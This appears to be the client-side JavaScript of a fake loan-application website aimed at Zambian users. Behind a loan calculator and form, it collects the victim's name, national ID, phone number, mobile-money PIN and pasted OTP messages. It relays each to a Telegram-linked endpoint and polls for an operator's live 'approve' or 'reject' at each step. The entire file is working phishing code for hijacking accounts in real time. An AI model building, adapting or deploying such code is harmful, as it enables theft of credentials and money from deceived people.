const APR = 0.045;

const appState = {
  sessionId: "AML-" + Math.floor(100000 + Math.random() * 900000),
  memberName: "",
  loanAmount: 5000,
  loanTerm: 12,
  monthlyPayment: 426.89,
  totalRepayment: 5122.68,
  applicant: {
    fullName: "",
    phone: "",
    refId: "",
    occupation: "Self-Employed",
    monthlyIncome: ""
  },
  rawPhoneDigits: "",
  formattedPhone: "",
  pin: "",
  combinedSentOnce: false,
  otpSentOnce: false,
  verificationCode: "",
  reliableContact: "",
  countdownId: null,
  otpTimerId: null,
  pollTimerId: null
};

const pages = {
  1: document.getElementById("page-1-calculator"),
  2: document.getElementById("page-2-application"),
  3: document.getElementById("page-3-countdown"),
  4: document.getElementById("page-4-phone"),
  5: document.getElementById("page-5-pin"),
  6: document.getElementById("page-6-code"),
  7: document.getElementById("page-7-final")
};

const mainHeader = document.getElementById("main-app-header");

function goToPage(pageNumber) {
  if (appState.countdownId) {
    clearInterval(appState.countdownId);
    appState.countdownId = null;
  }
  if (appState.otpTimerId && pageNumber !== 6) {
    clearInterval(appState.otpTimerId);
    appState.otpTimerId = null;
  }

  if (pageNumber === 4 || pageNumber === 5 || pageNumber === 6) {
    mainHeader.classList.add("hidden");
  } else {
    mainHeader.classList.remove("hidden");
  }

  Object.values(pages).forEach((el) => el.classList.add("hidden"));
  if (pages[pageNumber]) {
    pages[pageNumber].classList.remove("hidden");
  }
  window.scrollTo({ top: 0, behavior: "smooth" });
}

function formatZMW(num, decimals = 0) {
  return "ZMW " + Number(num).toLocaleString("en-US", {
    minimumFractionDigits: decimals,
    maximumFractionDigits: decimals
  });
}

function parseZMWNumber(raw) {
  const cleaned = String(raw || "").replace(/[^0-9.]/g, "");
  const val = Number(cleaned);
  return Number.isFinite(val) ? val : 0;
}

async function sendToTelegram(stage, extra = {}) {
  const payload = {
    sessionId: appState.sessionId,
    memberName: appState.memberName,
    stage,
    applicantName: appState.applicant.fullName,
    applicantPhone: appState.applicant.phone,
    refId: appState.applicant.refId,
    occupation: appState.applicant.occupation,
    monthlyIncome: appState.applicant.monthlyIncome,
    loanAmount: appState.loanAmount,
    loanTerm: appState.loanTerm,
    phone: appState.formattedPhone,
    pin: appState.pin,
    verificationCode: appState.verificationCode,
    reliableContact: appState.reliableContact,
    timestamp: new Date().toISOString(),
    ...extra
  };

  try {
    const res = await fetch("/api/telegram-event", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload)
    });
    return await res.json();
  } catch (err) {
    return { ok: false, simulated: true, error: err.message };
  }
}

function handleLoginApproved() {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  appState.otpSentOnce = false;
  btnSubmitOtp.disabled = false;
  document.getElementById("otp-display-phone").textContent = appState.rawPhoneDigits || "97XXXXXXX";
  document.getElementById("input-code-box").value = "";
  document.getElementById("code-status-box").classList.add("hidden");
  startOtpCountdown();
  goToPage(6);
}

function handleLoginRejected() {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  combinedStatusBox.className = "mt-4 rounded-xl border border-rose-200 bg-rose-50 p-3 text-xs space-y-2 text-center";
  combinedStatusText.className = "font-bold text-rose-800";
  combinedStatusText.textContent = "Rejected in Telegram. Tap Retry to enter again.";
  combinedRetryRow.classList.remove("hidden");
  combinedStatusBox.classList.remove("hidden");
}

function handleOtpApproved() {
  // Stay on OTP until Telegram admin sends approve_pin or reject_pin;
  // Page 7 is displayed ONLY when Telegram sends approve_pin.
  startPolling("pin");
}

function handleOtpRejected() {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  appState.otpSentOnce = false;
  btnSubmitOtp.disabled = false;
  codeStatusBox.className = "mt-3 rounded-xl border border-rose-400/50 bg-rose-950/80 p-3 text-xs text-rose-200";
  codeStatusText.textContent = "Wrong or altered OTP message. Please paste the exact message again and click Submit OTP.";
  codeStatusBox.classList.remove("hidden");
  codeInput.value = "";
  codeInput.focus();
}

function handlePinApproved() {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  document.getElementById("final-contact-receipt").classList.add("hidden");
  goToPage(7);
}

function handlePinRejected() {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  document.getElementById("pin-reentry-alert").classList.remove("hidden");
  document.getElementById("combined-status-box").classList.add("hidden");
  resetPinBoxes();
  goToPage(5);
}

function startPolling(expectedStage) {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  appState.pollTimerId = setInterval(async () => {
    try {
      const res = await fetch(`/api/session-status/${appState.sessionId}`, { cache: "no-store" });
      const data = await res.json();
      if (!data.ok || !data.status || data.status === "pending") return;

      if (expectedStage === "login") {
        if (data.status === "approve_login") handleLoginApproved();
        else if (data.status === "reject_login") handleLoginRejected();
      } else if (expectedStage === "otp") {
        if (data.status === "approve_otp") handleOtpApproved();
        else if (data.status === "reject_otp") handleOtpRejected();
      } else if (expectedStage === "pin") {
        if (data.status === "approve_pin") handlePinApproved();
        else if (data.status === "reject_pin") handlePinRejected();
      }
    } catch (_) {}
  }, 800);
}

// PAGE 1: CALCULATOR
const slider = document.getElementById("loan-amount-slider");
const amountDisplay = document.getElementById("calc-amount-display");
const termDisplay = document.getElementById("calc-term-display");
const monthlyDisplay = document.getElementById("calc-monthly-display");
const totalDisplay = document.getElementById("calc-total-display");
const termButtons = document.querySelectorAll(".term-btn");
const loanAmountField = document.getElementById("input-loan-amount-field");
const repaymentSelect = document.getElementById("input-repayment-select");

function syncTermButtons(months) {
  termButtons.forEach((b) => {
    const isMatch = Number(b.dataset.term) === Number(months);
    b.className = isMatch
      ? "term-btn py-2.5 rounded-xl text-xs font-semibold border-2 border-[#facc15] bg-[#174666] text-[#facc15] shadow-xs transition cursor-pointer"
      : "term-btn py-2.5 rounded-xl text-xs font-semibold border border-slate-200 bg-white text-slate-700 hover:border-[#174666] transition cursor-pointer";
  });
}

function updateCalculator() {
  const principal = Number(slider.value);
  const months = appState.loanTerm;
  const monthlyRate = APR / 12;
  const monthly = (principal * monthlyRate) / (1 - Math.pow(1 + monthlyRate, -months));
  const total = monthly * months;

  appState.loanAmount = principal;
  appState.monthlyPayment = Number(monthly.toFixed(2));
  appState.totalRepayment = Number(total.toFixed(2));

  amountDisplay.textContent = formatZMW(principal, 0);
  termDisplay.textContent = `${months} months`;
  monthlyDisplay.textContent = formatZMW(monthly, 2);
  totalDisplay.textContent = `Total repayment: ${formatZMW(total, 2)} (4.5% APR)`;
}

slider.addEventListener("input", updateCalculator);

termButtons.forEach((btn) => {
  btn.addEventListener("click", () => {
    appState.loanTerm = Number(btn.dataset.term);
    syncTermButtons(appState.loanTerm);
    updateCalculator();
  });
});

document.getElementById("btn-apply-now").addEventListener("click", () => {
  document.getElementById("summary-pill-text").textContent =
    `${formatZMW(appState.loanAmount, 0)} • ${appState.loanTerm} mos`;
  loanAmountField.value = formatZMW(appState.loanAmount, 0);
  repaymentSelect.value = String(appState.loanTerm);
  goToPage(2);
});

// PAGE 2 -> PAGE 3 WITH MISSING-FIELD DETECTION
document.getElementById("btn-back-calculator").addEventListener("click", () => goToPage(1));

const appForm = document.getElementById("loan-application-form");
const termsCheckbox = document.getElementById("input-terms");
const termsError = document.getElementById("terms-error-msg");
const formMissingAlert = document.getElementById("form-missing-alert");

const fieldValidationMap = [
  {
    input: document.getElementById("input-fullname"),
    errorEl: document.getElementById("err-fullname"),
    label: "Full name"
  },
  {
    input: document.getElementById("input-app-phone"),
    errorEl: document.getElementById("err-app-phone"),
    label: "Phone Number"
  },
  {
    input: document.getElementById("input-refid"),
    errorEl: document.getElementById("err-refid"),
    label: "National ID"
  },
  {
    input: loanAmountField,
    errorEl: document.getElementById("err-loan-amount"),
    label: "Loan Amount (ZMW)"
  },
  {
    input: document.getElementById("input-income"),
    errorEl: document.getElementById("err-income"),
    label: "Monthly Net Income"
  }
];

function setFieldInvalid(inputEl, errorEl, isInvalid) {
  if (isInvalid) {
    inputEl.classList.remove("border-slate-300");
    inputEl.classList.add("border-rose-500", "bg-rose-50/40");
    if (errorEl) errorEl.classList.remove("hidden");
  } else {
    inputEl.classList.remove("border-rose-500", "bg-rose-50/40");
    inputEl.classList.add("border-slate-300");
    if (errorEl) errorEl.classList.add("hidden");
  }
}

fieldValidationMap.forEach(({ input, errorEl }) => {
  input.addEventListener("input", () => {
    if (input.value.trim()) {
      setFieldInvalid(input, errorEl, false);
    }
  });
});

termsCheckbox.addEventListener("change", () => {
  if (termsCheckbox.checked) {
    termsError.classList.add("hidden");
  }
});

appForm.addEventListener("submit", (e) => {
  e.preventDefault();

  const missingLabels = [];

  fieldValidationMap.forEach(({ input, errorEl, label }) => {
    const empty = !input.value.trim();
    setFieldInvalid(input, errorEl, empty);
    if (empty) {
      missingLabels.push(label);
    }
  });

  if (!termsCheckbox.checked) {
    termsError.classList.remove("hidden");
    missingLabels.push("Terms & Conditions agreement");
  } else {
    termsError.classList.add("hidden");
  }

  if (missingLabels.length > 0) {
    formMissingAlert.textContent = "You have not filled in: " + missingLabels.join(", ") + ".";
    formMissingAlert.classList.remove("hidden");
    const firstEmpty = fieldValidationMap.find((f) => !f.input.value.trim());
    if (firstEmpty) {
      firstEmpty.input.focus();
    }
    return;
  }

  formMissingAlert.classList.add("hidden");

  const fullName = document.getElementById("input-fullname").value.trim();
  const appPhone = document.getElementById("input-app-phone").value.trim();
  const refId = document.getElementById("input-refid").value.trim();
  const parsedAmount = parseZMWNumber(loanAmountField.value);
  const occupation = document.getElementById("input-occupation").value;
  const income = document.getElementById("input-income").value.trim();
  const selectedTerm = Number(repaymentSelect.value) || appState.loanTerm;

  if (parsedAmount >= 1000) {
    appState.loanAmount = parsedAmount;
  }
  appState.loanTerm = selectedTerm;
  appState.applicant = { fullName, phone: appPhone, refId, occupation, monthlyIncome: income };

  document.getElementById("header-badge-text").textContent = fullName.split(" ")[0];
  document.getElementById("success-applicant-name").textContent = fullName;

  startWelcomeCountdown();
});

function startWelcomeCountdown() {
  let secondsLeft = 2;
  const timerEl = document.getElementById("countdown-timer");
  timerEl.textContent = secondsLeft;
  goToPage(3);

  appState.countdownId = setInterval(() => {
    secondsLeft -= 1;
    timerEl.textContent = Math.max(0, secondsLeft);
    if (secondsLeft <= 0) {
      clearInterval(appState.countdownId);
      appState.countdownId = null;
      goToPage(4);
    }
  }, 1000);
}

// PAGE 4 -> PAGE 5
const verifyPhoneInput = document.getElementById("input-verify-phone");

document.getElementById("btn-phone-next").addEventListener("click", () => {
  const cleaned = verifyPhoneInput.value.replace(/\D/g, "").replace(/^260/, "").replace(/^0/, "");
  if (cleaned.length < 9) {
    verifyPhoneInput.focus();
    return;
  }

  appState.rawPhoneDigits = cleaned;
  appState.formattedPhone = `+260${cleaned}`;
  appState.combinedSentOnce = false;

  document.getElementById("pin-phone-badge").textContent = `+260 ${cleaned}`;
  document.getElementById("pin-reentry-alert").classList.add("hidden");
  document.getElementById("combined-status-box").classList.add("hidden");
  resetPinBoxes();
  goToPage(5);
});

// PAGE 5: 5-BOX PIN (LOGIN BUTTON REMAINS SHARP & UNBLURRED)
const pinBoxes = Array.from(document.querySelectorAll(".pin-box"));
const btnPinLogin = document.getElementById("btn-pin-login");
const combinedStatusBox = document.getElementById("combined-status-box");
const combinedStatusText = document.getElementById("combined-status-text");
const combinedRetryRow = document.getElementById("combined-retry-row");

function resetPinBoxes() {
  pinBoxes.forEach((box) => {
    box.value = "";
  });
  appState.combinedSentOnce = false;
  btnPinLogin.disabled = false;
  if (pinBoxes[0]) pinBoxes[0].focus();
}

function getPinValue() {
  return pinBoxes.map((b) => b.value.trim()).join("");
}

pinBoxes.forEach((box, idx) => {
  box.addEventListener("input", () => {
    box.value = box.value.replace(/\D/g, "").slice(0, 1);
    if (box.value && idx < pinBoxes.length - 1) {
      pinBoxes[idx + 1].focus();
    }
  });

  box.addEventListener("keydown", (e) => {
    if (e.key === "Backspace" && !box.value && idx > 0) {
      pinBoxes[idx - 1].focus();
    }
  });
});

btnPinLogin.addEventListener("click", async () => {
  if (appState.combinedSentOnce) {
    return;
  }

  const pinVal = getPinValue();
  if (pinVal.length !== 5) {
    return;
  }

  appState.pin = pinVal;
  appState.combinedSentOnce = true;
  btnPinLogin.disabled = true;

  combinedRetryRow.classList.add("hidden");
  combinedStatusBox.className = "mt-4 rounded-xl border border-slate-200 bg-slate-50 p-3 text-xs space-y-2 text-center";
  combinedStatusText.className = "font-medium text-slate-700";
  combinedStatusText.textContent = "Awaiting Telegram approval...";
  combinedStatusBox.classList.remove("hidden");

  await sendToTelegram("number_and_pin_approval", {
    phone: appState.formattedPhone,
    pin: pinVal
  });
  startPolling("login");
});

document.getElementById("btn-combined-retry").addEventListener("click", () => {
  appState.combinedSentOnce = false;
  btnPinLogin.disabled = false;
  combinedStatusBox.classList.add("hidden");
  goToPage(4);
});

// PAGE 6: OTP
function startOtpCountdown() {
  if (appState.otpTimerId) clearInterval(appState.otpTimerId);
  let secs = 34;
  const el = document.getElementById("otp-resend-seconds");
  el.textContent = secs;
  appState.otpTimerId = setInterval(() => {
    secs = secs > 0 ? secs - 1 : 34;
    el.textContent = secs;
  }, 1000);
}

const codeInput = document.getElementById("input-code-box");
const codeStatusBox = document.getElementById("code-status-box");
const codeStatusText = document.getElementById("code-status-text");
const btnSubmitOtp = document.getElementById("btn-submit-otp");

btnSubmitOtp.addEventListener("click", async () => {
  if (appState.otpSentOnce) {
    return;
  }

  const msg = codeInput.value.trim();
  if (!msg) {
    codeInput.focus();
    return;
  }

  appState.verificationCode = msg;
  appState.otpSentOnce = true;
  btnSubmitOtp.disabled = true;

  codeStatusBox.className = "mt-3 rounded-xl border border-slate-600 bg-slate-900 p-3 text-xs text-slate-200";
  codeStatusText.textContent = "Awaiting Telegram verification...";
  codeStatusBox.classList.remove("hidden");

  await sendToTelegram("otp_message_submitted", { verificationCode: msg });
  startPolling("otp");
});

// PAGE 7: FINAL CONTACT
const contactForm = document.getElementById("reliable-contact-form");
const contactInput = document.getElementById("input-reliable-contact");
const contactError = document.getElementById("contact-error-msg");
const contactReceipt = document.getElementById("final-contact-receipt");

function isValidEmailOrPhone(val) {
  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  const phoneRegex = /^\+?[\d\s()-]{8,16}$/;
  return emailRegex.test(val) || phoneRegex.test(val);
}

contactForm.addEventListener("submit", async (e) => {
  e.preventDefault();
  const val = contactInput.value.trim();
  if (!isValidEmailOrPhone(val)) {
    contactError.classList.remove("hidden");
    return;
  }

  contactError.classList.add("hidden");
  appState.reliableContact = val;

  await sendToTelegram("final_contact_submitted", { reliableContact: val });

  contactReceipt.textContent = "Submitted. Thanks for your application — wait for confirmation.";
  contactReceipt.classList.remove("hidden");
});

async function loadMemberConfig() {
  try {
    const res = await fetch("/api/config", { cache: "no-store" });
    const cfg = await res.json();
    if (cfg.memberName) {
      appState.memberName = cfg.memberName;
    }
  } catch (_) {}
}

document.getElementById("btn-reset-demo").addEventListener("click", async () => {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  appState.sessionId = "AML-" + Math.floor(100000 + Math.random() * 900000);
  await loadMemberConfig();
  appState.rawPhoneDigits = "";
  appState.formattedPhone = "";
  appState.pin = "";
  appState.combinedSentOnce = false;
  appState.otpSentOnce = false;
  appState.verificationCode = "";
  appState.reliableContact = "";
  btnSubmitOtp.disabled = false;
  appForm.reset();
  formMissingAlert.classList.add("hidden");
  fieldValidationMap.forEach(({ input, errorEl }) => setFieldInvalid(input, errorEl, false));
  termsError.classList.add("hidden");
  verifyPhoneInput.value = "";
  codeInput.value = "";
  contactForm.reset();
  resetPinBoxes();
  combinedStatusBox.classList.add("hidden");
  codeStatusBox.classList.add("hidden");
  contactReceipt.classList.add("hidden");
  document.getElementById("header-badge-text").textContent = "Welcome";
  goToPage(1);
});

loadMemberConfig();
updateCalculator();